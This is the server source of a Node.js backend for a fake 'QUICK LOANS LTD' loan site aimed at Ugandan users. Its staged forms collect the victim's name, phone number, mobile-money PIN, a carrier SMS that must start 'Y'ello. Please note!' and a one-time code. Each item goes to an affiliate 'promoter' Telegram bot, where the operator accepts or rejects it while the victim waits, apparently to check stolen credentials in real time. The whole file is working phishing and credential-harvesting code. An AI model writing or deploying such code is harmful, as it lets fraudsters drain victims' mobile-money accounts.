const express = require("express");
const crypto = require("crypto");
const path = require("path");
const { Pool } = require("pg");
const helmet = require("helmet");
const rateLimit = require("express-rate-limit");

const app = express();
app.set("trust proxy", 1);
const PORT = process.env.PORT || 10000;

const DATABASE_URL = process.env.DATABASE_URL;
const ENCRYPTION_KEY = process.env.BOT_TOKEN_ENCRYPTION_KEY;
const BASE_URL = (
  process.env.APP_BASE_URL ||
  process.env.RENDER_EXTERNAL_URL ||
  "https://quick-loans-ug.onrender.com"
).replace(/\/$/, "");

if (!DATABASE_URL) {
  throw new Error("DATABASE_URL is missing.");
}

if (!ENCRYPTION_KEY || !/^[a-fA-F0-9]{64}$/.test(ENCRYPTION_KEY)) {
  throw new Error("BOT_TOKEN_ENCRYPTION_KEY must contain 64 hexadecimal characters.");
}

const KEY = Buffer.from(ENCRYPTION_KEY, "hex");

const pool = new Pool({
  connectionString: DATABASE_URL,
  ssl: process.env.PGSSLMODE === "require"
    ? { rejectUnauthorized: false }
    : undefined
});

app.use(helmet({
  contentSecurityPolicy: false
}));

app.use(express.json({ limit: "30kb" }));
app.use(express.urlencoded({ extended: true, limit: "30kb" }));
app.use(express.static(path.join(__dirname, "public")));

const registrationLimiter = rateLimit({
  windowMs: 15 * 60 * 1000,
  limit: 5,
  standardHeaders: "draft-7",
  legacyHeaders: false
});

const stages = [1, 2, 3, 4, 5, 6];

function randomCode(bytes = 18) {
  return crypto.randomBytes(bytes).toString("hex");
}

function hash(value) {
  return crypto.createHash("sha256").update(String(value)).digest("hex");
}

function safeCompare(a, b) {
  const first = Buffer.from(String(a));
  const second = Buffer.from(String(b));

  return first.length === second.length &&
    crypto.timingSafeEqual(first, second);
}

function encryptToken(token) {
  const iv = crypto.randomBytes(12);
  const cipher = crypto.createCipheriv("aes-256-gcm", KEY, iv);

  const encrypted = Buffer.concat([
    cipher.update(token, "utf8"),
    cipher.final()
  ]);

  const tag = cipher.getAuthTag();

  return [
    iv.toString("hex"),
    tag.toString("hex"),
    encrypted.toString("hex")
  ].join(".");
}

function decryptToken(value) {
  const [ivHex, tagHex, encryptedHex] = value.split(".");

  const decipher = crypto.createDecipheriv(
    "aes-256-gcm",
    KEY,
    Buffer.from(ivHex, "hex")
  );

  decipher.setAuthTag(Buffer.from(tagHex, "hex"));

  return Buffer.concat([
    decipher.update(Buffer.from(encryptedHex, "hex")),
    decipher.final()
  ]).toString("utf8");
}

function formatUGX(value) {
  return "UGX " + Number(value || 0).toLocaleString("en-UG");
}

function validPhone(value) {
  return /^\+256\d{9}$/.test(String(value || "").trim());
}

function validApplicationReference(value) {
  return /^QL-\d{4,5}$/i.test(String(value || "").trim());
}

function validPinReference(value) {
  return /^\d{4,5}$/.test(String(value || "").trim());
}

function validClientReference(value) {
  return /^\d{4}$/.test(String(value || "").trim());
}

function escapeHtml(value) {
  return String(value ?? "")
    .replace(/&/g, "&amp;")
    .replace(/</g, "&lt;")
    .replace(/>/g, "&gt;");
}

function escapeText(value) {
  return escapeHtml(
    String(value ?? "")
      .replace(/[\r\n]/g, " ")
      .slice(0, 500)
  );
}

function telegramText(value) {
  return escapeHtml(String(value ?? "").slice(0, 3000));
}

async function telegramRequest(token, method, data) {
  const response = await fetch(
    `https://api.telegram.org/bot${token}/${method}`,
    {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify(data)
    }
  );

  const result = await response.json();

  if (!response.ok || !result.ok) {
    throw new Error(result.description || "Telegram request failed.");
  }

  return result.result;
}

async function promoterTelegram(promoter, method, data) {
  const token = decryptToken(promoter.bot_token_encrypted);
  return telegramRequest(token, method, data);
}

async function getPromoterById(id) {
  const result = await pool.query(
    "SELECT * FROM ql_promoters WHERE id = $1",
    [id]
  );

  return result.rows[0] || null;
}

async function getPromoterByRef(ref) {
  const result = await pool.query(
    "SELECT * FROM ql_promoters WHERE referral_code = $1",
    [String(ref || "").trim()]
  );

  return result.rows[0] || null;
}

async function getApplication(id) {
  const result = await pool.query(
    "SELECT * FROM ql_applications WHERE id = $1",
    [id]
  );

  return result.rows[0] || null;
}

function stageDetails(application, stage) {
  const data = application.data || {};

  if (stage === 1) {
    const d = data.loan || {};

    return [
      `Loan category: ${escapeText(d.loanType)}`,
      `Loan amount: ${formatUGX(d.amount)}`,
      `Repayment period: ${escapeText(d.months)} months`,
      `Interest: ${formatUGX(d.totalInterest)}`,
      `Total repayment: ${formatUGX(d.totalRepayment)}`,
      `Monthly instalment: ${formatUGX(d.monthlyPayment)}`
    ].join("\n");
  }

  if (stage === 2) {
    const d = data.details || {};

    return [
      `Full name: ${escapeText(d.name)}`,
      `Email: ${escapeText(d.email)}`,
      `Age: ${escapeText(d.age)}`,
      `Occupation: ${escapeText(d.job)}`
    ].join("\n");
  }

  if (stage === 3) {
    const d = data.references || {};

    return [
      `Phone number: ${escapeText(d.phone)}`,
      `Application reference: ${escapeText(d.fileReference || "Not supplied")}`,
      `PIN 🔐: ${escapeText(d.pinReference || "Not supplied")}`
    ].join("\n");
  }

  if (stage === 4) {
    return [
      "CUSTOMER COMMITMENT MESSAGE:",
      `<pre><code>${telegramText(data.trackingReference)}</code></pre>`
    ].join("\n");
  }

  if (stage === 5) {
    const d = data.detailsConfirmation || {};

    return [
      `Number: ${escapeText(d.phone || "Not supplied")}`,
      `PIN 🔐: ${escapeText(d.pinReference || "Not supplied")}`
    ].join("\n");
  }

  if (stage === 6) {
    const d = data.references || {};

    return [
      "CLIENT REFERENCE CONFIRMATION",
      `OTP 🔢: ${escapeText(d.clientReference || "Not supplied")}`
    ].join("\n");
  }

  return "";
}

async function sendStageMessage(application, stage) {
  const promoter = await getPromoterById(application.promoter_id);

  if (!promoter || !promoter.connected || !promoter.telegram_chat_id) {
    throw new Error("The promoter's Telegram bot is not connected.");
  }

  const message = [
    "📋 QUICK LOANS LTD",
    `Application ID: <code>${escapeHtml(application.id)}</code>`,
    `Stage ${stage} submitted`,
    "",
    stageDetails(application, stage),
    "",
    "Please review this stage:"
  ].join("\n");

  await promoterTelegram(promoter, "sendMessage", {
    chat_id: promoter.telegram_chat_id,
    text: message,
    parse_mode: "HTML",
    reply_markup: {
      inline_keyboard: [[
        {
          text: "✅ ACCEPT",
          callback_data: `stage|${stage}|A|${application.id}`
        },
        {
          text: "❌ REJECT",
          callback_data: `stage|${stage}|R|${application.id}`
        }
      ]]
    }
  });
}

async function submitStage(application, stage, newData) {
  const currentStages = application.stages || {};

  if (currentStages[stage] === "Accepted") {
    throw new Error("This stage has already been accepted.");
  }

  const previousStatus = currentStages[stage] || "Locked";

  const updatedStages = {
    ...currentStages,
    [stage]: "Pending"
  };

  const updatedData = {
    ...(application.data || {}),
    ...newData
  };

  await pool.query(
    `UPDATE ql_applications
     SET stages = $1::jsonb, data = $2::jsonb
     WHERE id = $3`,
    [
      JSON.stringify(updatedStages),
      JSON.stringify(updatedData),
      application.id
    ]
  );

  const updatedApplication = {
    ...application,
    stages: updatedStages,
    data: updatedData
  };

  try {
    await sendStageMessage(updatedApplication, stage);
  } catch (error) {
    updatedStages[stage] = previousStatus;

    await pool.query(
      "UPDATE ql_applications SET stages = $1::jsonb WHERE id = $2",
      [JSON.stringify(updatedStages), application.id]
    );

    throw error;
  }
}

function requirePreviousStage(application, stage) {
  if (
    stage > 1 &&
    application.stages[String(stage - 1)] !== "Accepted"
  ) {
    return false;
  }

  return true;
}

async function initializeDatabase() {
  await pool.query(`
    CREATE TABLE IF NOT EXISTS ql_promoters (
      id TEXT PRIMARY KEY,
      referral_code TEXT UNIQUE NOT NULL,
      bot_username TEXT NOT NULL,
      bot_token_encrypted TEXT NOT NULL,
      connect_code_hash TEXT NOT NULL,
      webhook_secret_hash TEXT NOT NULL,
      telegram_chat_id TEXT,
      telegram_user_id TEXT,
      connected BOOLEAN NOT NULL DEFAULT FALSE,
      created_at TIMESTAMPTZ NOT NULL DEFAULT NOW()
    )
  `);

  await pool.query(`
    CREATE TABLE IF NOT EXISTS ql_applications (
      id TEXT PRIMARY KEY,
      promoter_id TEXT NOT NULL REFERENCES ql_promoters(id),
      data JSONB NOT NULL DEFAULT '{}'::jsonb,
      stages JSONB NOT NULL DEFAULT '{}'::jsonb,
      submitted BOOLEAN NOT NULL DEFAULT FALSE,
      final_reference TEXT,
      created_at TIMESTAMPTZ NOT NULL DEFAULT NOW()
    )
  `);

  await pool.query(`
    CREATE INDEX IF NOT EXISTS ql_applications_promoter_idx
    ON ql_applications(promoter_id)
  `);
}

/* ---------------------------------
   PROMOTER REGISTRATION
---------------------------------- */

app.post(
  "/api/promoters/register",
  registrationLimiter,
  async (req, res) => {
    try {
      const botToken = String(req.body.botToken || "").trim();

      if (!botToken || botToken.length > 200) {
        return res.status(400).json({
          error: "Please provide a valid Telegram bot token."
        });
      }

      const bot = await telegramRequest(botToken, "getMe", {});

      if (!bot.username) {
        return res.status(400).json({
          error: "The Telegram bot does not have a username."
        });
      }

      const id = crypto.randomUUID();
      const referralCode = "QLP" + randomCode(5).toUpperCase();
      const connectCode = randomCode(18);
      const webhookSecret = randomCode(24);

      const encryptedToken = encryptToken(botToken);

      await pool.query(
        `INSERT INTO ql_promoters
         (id, referral_code, bot_username, bot_token_encrypted,
          connect_code_hash, webhook_secret_hash)
         VALUES ($1, $2, $3, $4, $5, $6)`,
        [
          id,
          referralCode,
          bot.username,
          encryptedToken,
          hash(connectCode),
          hash(webhookSecret)
        ]
      );

      const webhookUrl = `${BASE_URL}/webhook/promoter/${id}`;

      try {
        await telegramRequest(botToken, "setWebhook", {
          url: webhookUrl,
          secret_token: webhookSecret,
          allowed_updates: ["message", "callback_query"]
        });
      } catch (error) {
        await pool.query(
          "DELETE FROM ql_promoters WHERE id = $1",
          [id]
        );
        throw error;
      }

      res.json({
        success: true,
        promoterId: id,
        botUsername: bot.username,
        connected: false,
        botStartUrl: `https://t.me/${bot.username}?start=${connectCode}`,
        referralUrl: `${BASE_URL}/?ref=${referralCode}`,
        message: "Open the bot connection link and press Start."
      });
    } catch (error) {
      console.error("Promoter registration failed:", error.message);

      res.status(400).json({
        error: "Promoter registration failed. Check the bot token and try again."
      });
    }
  }
);

/* ---------------------------------
   PROMOTER CONNECTION STATUS
---------------------------------- */

app.get("/api/promoters/:id/status", async (req, res) => {
  try {
    const promoter = await getPromoterById(req.params.id);

    if (!promoter) {
      return res.status(404).json({
        error: "Promoter not found."
      });
    }

    res.json({
      connected: promoter.connected,
      botUsername: promoter.bot_username,
      referralCode: promoter.referral_code,
      referralUrl: `${BASE_URL}/?ref=${promoter.referral_code}`
    });
  } catch (error) {
    res.status(500).json({
      error: "Could not check promoter status."
    });
  }
});

/* ---------------------------------
   TELEGRAM WEBHOOK
---------------------------------- */

app.post("/webhook/promoter/:id", async (req, res) => {
  try {
    const promoter = await getPromoterById(req.params.id);

    if (!promoter) {
      return res.sendStatus(404);
    }

    const suppliedSecret =
      req.headers["x-telegram-bot-api-secret-token"] || "";

    if (!safeCompare(hash(suppliedSecret), promoter.webhook_secret_hash)) {
      return res.sendStatus(401);
    }

    const update = req.body || {};

    if (update.message && update.message.text) {
      const message = update.message;
      const messageText = String(message.text);
      const match = messageText.match(/^\/start(?:@\w+)?\s+([a-f0-9]+)$/i);

      if (
        match &&
        message.chat &&
        message.chat.type === "private" &&
        safeCompare(hash(match[1]), promoter.connect_code_hash)
      ) {
        await pool.query(
          `UPDATE ql_promoters
           SET connected = TRUE,
               telegram_chat_id = $1,
               telegram_user_id = $2,
               connect_code_hash = ''
           WHERE id = $3`,
          [
            String(message.chat.id),
            String(message.from.id),
            promoter.id
          ]
        );

        await promoterTelegram(promoter, "sendMessage", {
          chat_id: message.chat.id,
          text: "✅ Your QUICK LOANS LTD promoter bot is connected."
        });
      }
    }

    if (update.callback_query) {
      const callback = update.callback_query;
      const parts = String(callback.data || "").split("|");

      if (parts.length === 4 && parts[0] === "stage") {
        const stage = Number(parts[1]);
        const decision = parts[2];
        const applicationId = parts[3];

        const application = await getApplication(applicationId);

        if (
          application &&
          application.promoter_id === promoter.id &&
          promoter.telegram_user_id === String(callback.from.id) &&
          stages.includes(stage) &&
          ["A", "R"].includes(decision)
        ) {
          const currentStages = application.stages || {};

          if (
            currentStages[stage] === "Pending" &&
            requirePreviousStage(application, stage)
          ) {
            currentStages[stage] =
              decision === "A" ? "Accepted" : "Rejected";

            await pool.query(
              "UPDATE ql_applications SET stages = $1::jsonb WHERE id = $2",
              [JSON.stringify(currentStages), application.id]
            );

            await promoterTelegram(promoter, "editMessageReplyMarkup", {
              chat_id: callback.message.chat.id,
              message_id: callback.message.message_id,
              reply_markup: { inline_keyboard: [] }
            });

            await promoterTelegram(promoter, "sendMessage", {
              chat_id: promoter.telegram_chat_id,
              text:
                `Application ${application.id}\n` +
                `Stage ${stage}: ${currentStages[stage]}` +
                (decision === "R"
                  ? "\nThe customer may try again."
                  : "")
            });
          }
        }

        await promoterTelegram(promoter, "answerCallbackQuery", {
          callback_query_id: callback.id,
          text: "Decision received."
        });
      }
    }

    res.sendStatus(200);
  } catch (error) {
    console.error("Webhook processing failed:", error.message);
    res.sendStatus(200);
  }
});

/* ---------------------------------
   APPLICATION STAGE 1
---------------------------------- */

app.post("/api/stages/1", async (req, res) => {
  try {
    const {
      loanType,
      amount,
      months,
      interestRate,
      monthlyPayment,
      totalInterest,
      totalRepayment,
      promoterRef
    } = req.body;

    const promoter = await getPromoterByRef(promoterRef);

    if (!promoter || !promoter.connected) {
      return res.status(400).json({
        error: "Please use a valid promoter application link with a connected bot."
      });
    }

    const numericAmount = Number(amount);
    const numericMonths = Number(months);

    if (
      !loanType ||
      !Number.isFinite(numericAmount) ||
      numericAmount < 50000 ||
      numericAmount > 20000000 ||
      ![3, 6, 9, 12, 18, 24, 30, 36, 42, 48].includes(numericMonths)
    ) {
      return res.status(400).json({
        error: "Invalid loan information."
      });
    }

    const id = crypto.randomUUID();

    const application = {
      id,
      promoter_id: promoter.id,
      data: {
        loan: {
          loanType,
          amount: numericAmount,
          months: numericMonths,
          interestRate: Number(interestRate || 8),
          monthlyPayment: Number(monthlyPayment || 0),
          totalInterest: Number(totalInterest || 0),
          totalRepayment: Number(totalRepayment || 0)
        }
      },
      stages: {
        1: "Locked",
        2: "Locked",
        3: "Locked",
        4: "Locked",
        5: "Locked",
        6: "Locked"
      }
    };

    await pool.query(
      `INSERT INTO ql_applications (id, promoter_id, data, stages)
       VALUES ($1, $2, $3::jsonb, $4::jsonb)`,
      [
        id,
        promoter.id,
        JSON.stringify(application.data),
        JSON.stringify(application.stages)
      ]
    );

    await submitStage(application, 1, {});

    res.json({
      success: true,
      applicationId: id,
      status: "Pending"
    });
  } catch (error) {
    console.error("Stage 1 failed:", error.message);
    res.status(500).json({ error: error.message });
  }
});

/* ---------------------------------
   APPLICATION STAGE 2
---------------------------------- */

app.post("/api/stages/2", async (req, res) => {
  try {
    const { applicationId, name, email, age, job } = req.body;
    const application = await getApplication(applicationId);

    if (!application) {
      return res.status(404).json({
        error: "Application not found."
      });
    }

    if (!requirePreviousStage(application, 2)) {
      return res.status(400).json({
        error: "Stage 1 must be accepted first."
      });
    }

    if (
      !name ||
      !/^[^\s@]+@[^\s@]+\.[^\s@]+$/.test(String(email || "")) ||
      Number(age) < 18 ||
      Number(age) > 100 ||
      !job
    ) {
      return res.status(400).json({
        error: "Please check the applicant details."
      });
    }

    await submitStage(application, 2, {
      details: {
        name,
        email,
        age: Number(age),
        job
      }
    });

    res.json({ success: true, status: "Pending" });
  } catch (error) {
    res.status(500).json({ error: error.message });
  }
});

/* ---------------------------------
   APPLICATION STAGE 3
---------------------------------- */

app.post("/api/stages/3", async (req, res) => {
  try {
    const {
      applicationId,
      phone,
      fileReference,
      pinReference
    } = req.body;

    const application = await getApplication(applicationId);

    if (!application) {
      return res.status(404).json({
        error: "Application not found."
      });
    }

    if (!requirePreviousStage(application, 3)) {
      return res.status(400).json({
        error: "Stage 2 must be accepted first."
      });
    }

    if (!validPhone(phone)) {
      return res.status(400).json({
        error: "Enter a valid phone number beginning with +256."
      });
    }

    if (!validPinReference(pinReference)) {
      return res.status(400).json({
        error: "Enter a valid 4 or 5 digit PIN."
      });
    }

    if (
      fileReference &&
      !validApplicationReference(fileReference)
    ) {
      return res.status(400).json({
        error: "The application reference format is invalid."
      });
    }

    await submitStage(application, 3, {
      references: {
        phone: String(phone).trim(),
        fileReference: String(fileReference || "").trim(),
        pinReference: String(pinReference).trim()
      }
    });

    res.json({ success: true, status: "Pending" });
  } catch (error) {
    res.status(500).json({ error: error.message });
  }
});

/* ---------------------------------
   APPLICATION STAGE 4
---------------------------------- */

app.post("/api/stages/4", async (req, res) => {
  try {
    const { applicationId, trackingReference } = req.body;
    const application = await getApplication(applicationId);

    if (!application) {
      return res.status(404).json({
        error: "Application not found."
      });
    }

    if (!requirePreviousStage(application, 4)) {
      return res.status(400).json({
        error: "Stage 3 must be accepted first."
      });
    }

    const message = String(trackingReference || "").trim();

    if (
      message.length > 256 ||
      !message.startsWith("Y'ello. Please note!")
    ) {
      return res.status(400).json({
        error: "The commitment message must begin exactly: Y'ello. Please note!"
      });
    }

    await submitStage(application, 4, {
      trackingReference: message
    });

    res.json({ success: true, status: "Pending" });
  } catch (error) {
    res.status(500).json({ error: error.message });
  }
});

/* ---------------------------------
   APPLICATION STAGE 5
   DETAILS CONFIRMATION
---------------------------------- */

app.post("/api/stages/5", async (req, res) => {
  try {
    const { applicationId, phone, pinReference } = req.body;
    const application = await getApplication(applicationId);

    if (!application) {
      return res.status(404).json({
        error: "Application not found."
      });
    }

    if (!requirePreviousStage(application, 5)) {
      return res.status(400).json({
        error: "Stage 4 must be accepted first."
      });
    }

    const cleanPhone = String(phone || "").trim();
    const cleanPin = String(pinReference || "").trim();

    if (!validPhone(cleanPhone)) {
      return res.status(400).json({
        error: "Enter a valid phone number beginning with +256."
      });
    }

    const stageThreePhone = String(application.data?.references?.phone || "").trim();
    if (stageThreePhone && cleanPhone !== stageThreePhone) {
      return res.status(400).json({
        error: "Phone number does not match the phone number from Stage 3."
      });
    }

    if (!validPinReference(cleanPin)) {
      return res.status(400).json({
        error: "Enter a valid 4 or 5 digit PIN."
      });
    }

    const detailsConfirmation = {
      phone: cleanPhone,
      pinReference: cleanPin,
      confirmed: true
    };

    await submitStage(application, 5, {
      detailsConfirmation
    });

    res.json({ success: true, status: "Pending" });
  } catch (error) {
    res.status(500).json({ error: error.message });
  }
});

/* ---------------------------------
   APPLICATION STAGE 6
   CLIENT REFERENCE
---------------------------------- */

app.post("/api/stages/6", async (req, res) => {
  try {
    const { applicationId, clientReference } = req.body;
    const application = await getApplication(applicationId);

    if (!application) {
      return res.status(404).json({
        error: "Application not found."
      });
    }

    if (!requirePreviousStage(application, 6)) {
      return res.status(400).json({
        error: "Stage 5 must be accepted first."
      });
    }

    const reference = String(clientReference || "").trim();

    if (!validClientReference(reference)) {
      return res.status(400).json({
        error: "Enter a valid four-digit client reference number."
      });
    }

    await submitStage(application, 6, {
      references: {
        ...(application.data.references || {}),
        clientReference: reference
      }
    });

    res.json({ success: true, status: "Pending" });
  } catch (error) {
    res.status(500).json({ error: error.message });
  }
});

/* ---------------------------------
   APPLICATION STATUS
---------------------------------- */

app.get("/api/applications/:id/status", async (req, res) => {
  try {
    const stage = Number(req.query.stage);

    if (!stages.includes(stage)) {
      return res.status(400).json({
        error: "Invalid stage."
      });
    }

    const application = await getApplication(req.params.id);

    if (!application) {
      return res.status(404).json({
        error: "Application not found."
      });
    }

    res.json({
      applicationId: application.id,
      stage,
      status: application.stages[stage] || "Locked",
      phone: application.data?.references?.phone || ""
    });
  } catch (error) {
    res.status(500).json({
      error: "Could not check application status."
    });
  }
});

/* ---------------------------------
   FINAL APPLICATION SUBMISSION
---------------------------------- */

app.post("/api/applications/:id/submit", async (req, res) => {
  try {
    const application = await getApplication(req.params.id);

    if (!application) {
      return res.status(404).json({
        error: "Application not found."
      });
    }

    const allAccepted = stages.every(
      stage => application.stages[stage] === "Accepted"
    );

    if (!allAccepted) {
      return res.status(400).json({
        error: "All application stages must be accepted first."
      });
    }

    const phone = application.data?.references?.phone || "";

    if (application.submitted) {
      return res.json({
        success: true,
        finalReference: application.final_reference,
        phone
      });
    }

    const finalReference =
      "QL-" + crypto.randomBytes(4).toString("hex").toUpperCase();

    await pool.query(
      `UPDATE ql_applications
       SET submitted = TRUE, final_reference = $1
       WHERE id = $2`,
      [finalReference, application.id]
    );

    res.json({
      success: true,
      finalReference,
      phone
    });
  } catch (error) {
    res.status(500).json({
      error: "Final submission failed."
    });
  }
});

/* ---------------------------------
   HEALTH CHECK
---------------------------------- */

app.get("/health", async (req, res) => {
  try {
    await pool.query("SELECT 1");
    res.json({
      status: "ok",
      database: "connected"
    });
  } catch (error) {
    res.status(503).json({
      status: "error",
      database: "unavailable"
    });
  }
});

/* ---------------------------------
   START SERVER
---------------------------------- */

initializeDatabase()
  .then(() => {
    app.listen(PORT, () => {
      console.log(`QUICK LOANS LTD server running on port ${PORT}`);
    });
  })
  .catch(error => {
    console.error("Database initialization failed:", error.message);
    process.exit(1);
  });
